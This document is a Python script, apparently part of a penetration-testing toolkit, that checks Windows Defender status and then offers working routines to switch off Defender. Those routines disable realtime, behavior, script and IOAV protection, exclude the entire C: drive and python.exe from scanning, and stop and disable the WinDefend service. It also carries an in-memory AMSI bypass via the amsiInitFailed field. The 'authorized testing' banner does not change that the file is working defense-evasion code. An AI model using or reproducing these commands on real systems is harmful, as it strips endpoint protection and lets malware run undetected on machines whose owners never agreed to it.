# =============================================
# WINDOWS DEFENDER STATUS CHECKER & BYPASS
# For authorized testing environments only
# =============================================

import os
import sys
import ctypes
import subprocess
import json

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", ".."))

from core.pentest_logger import PentestLogger


def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        return False


def run_as_admin():
    if not is_admin():
        script = os.path.abspath(sys.argv[0])
        try:
            ctypes.windll.shell32.ShellExecuteW(
                None, "runas", sys.executable, f'"{script}"', None, 1
            )
            sys.exit()
        except Exception:
            pass


def get_defender_status():
    """Check Windows Defender status without modifying anything."""
    status = {}

    commands = {
        "real_time": 'powershell -Command "Get-MpPreference | Select-Object -ExpandProperty DisableRealtimeMonitoring"',
        "behavior": 'powershell -Command "Get-MpPreference | Select-Object -ExpandProperty DisableBehaviorMonitoring"',
        "script_scan": 'powershell -Command "Get-MpPreference | Select-Object -ExpandProperty DisableScriptScanning"',
        "tamper_protection": 'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Features" /v TamperProtection',
        "exclusions_path": 'powershell -Command "Get-MpPreference | Select-Object -ExpandProperty ExclusionPath"',
        "exclusions_process": 'powershell -Command "Get-MpPreference | Select-Object -ExpandProperty ExclusionProcess"',
        "service_status": 'sc query WinDefend',
    }

    for key, cmd in commands.items():
        try:
            result = subprocess.run(
                cmd, shell=True, capture_output=True, text=True, timeout=15
            )
            status[key] = {
                "output": result.stdout.strip(),
                "error": result.stderr.strip() if result.returncode != 0 else None,
            }
        except Exception as e:
            status[key] = {"output": "", "error": str(e)}

    return status


def disable_defender():
    """Disable Defender components (requires admin)."""
    commands = [
        ("Disable realtime monitoring", 'powershell -Command "Set-MpPreference -DisableRealtimeMonitoring $true"'),
        ("Disable behavior monitoring", 'powershell -Command "Set-MpPreference -DisableBehaviorMonitoring $true"'),
        ("Disable script scanning", 'powershell -Command "Set-MpPreference -DisableScriptScanning $true"'),
        ("Disable IOAV protection", 'powershell -Command "Set-MpPreference -DisableIOAVProtection $true"'),
        ("Add C: exclusion", 'powershell -Command "Add-MpPreference -ExclusionPath \'C:\\\'"'),
        ("Add python.exe exclusion", 'powershell -Command "Add-MpPreference -ExclusionProcess \'python.exe\'"'),
        ("Add pythonw.exe exclusion", 'powershell -Command "Add-MpPreference -ExclusionProcess \'pythonw.exe\'"'),
        ("Stop WinDefend service", "sc stop WinDefend"),
        ("Disable WinDefend service", "sc config WinDefend start=disabled"),
    ]

    results = []
    for name, cmd in commands:
        try:
            result = subprocess.run(cmd, shell=True, capture_output=True, timeout=10)
            success = result.returncode == 0
            results.append({"name": name, "success": success, "output": result.stdout.strip()})
        except Exception as e:
            results.append({"name": name, "success": False, "output": str(e)})

    return results


def bypass_amsi():
    """Bypass AMSI in current PowerShell session."""
    amsi_script = """
    $amsi = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
    $amsi.GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
    """
    try:
        result = subprocess.run(
            ["powershell", "-ExecutionPolicy", "Bypass", "-Command", amsi_script],
            capture_output=True,
            text=True,
            timeout=10,
        )
        return result.returncode == 0
    except Exception:
        return False


def interactive_mode():
    logger = PentestLogger("defender_bypass")

    print("""
    ╔══════════════════════════════════════════╗
    ║     WINDOWS DEFENDER TOOLKIT             ║
    ║     Authorized Testing Only               ║
    ╚══════════════════════════════════════════╝
    """)

    if os.name != "nt":
        logger.error("This tool only works on Windows")
        return

    print("  [1] Check Defender status (read-only)")
    print("  [2] Disable Defender components (requires admin)")
    print("  [3] Bypass AMSI")
    print("  [0] Back")

    choice = input("\n  Select: ").strip()

    if choice == "1":
        logger.info("Checking Defender status...")
        status = get_defender_status()
        for key, val in status.items():
            if val["error"]:
                logger.warning(f"{key}: {val['error']}")
            else:
                logger.info(f"{key}: {val['output'][:100]}")

    elif choice == "2":
        if not is_admin():
            logger.warning("Not running as admin. Attempting privilege escalation...")
            run_as_admin()
            return

        logger.info("Disabling Defender components...")
        results = disable_defender()
        for r in results:
            if r["success"]:
                logger.success(r["name"])
            else:
                logger.error(f"{r['name']}: {r['output']}")

    elif choice == "3":
        logger.info("Bypassing AMSI...")
        if bypass_amsi():
            logger.success("AMSI bypassed successfully")
        else:
            logger.error("AMSI bypass failed")

    logger.save_report()


if __name__ == "__main__":
    interactive_mode()
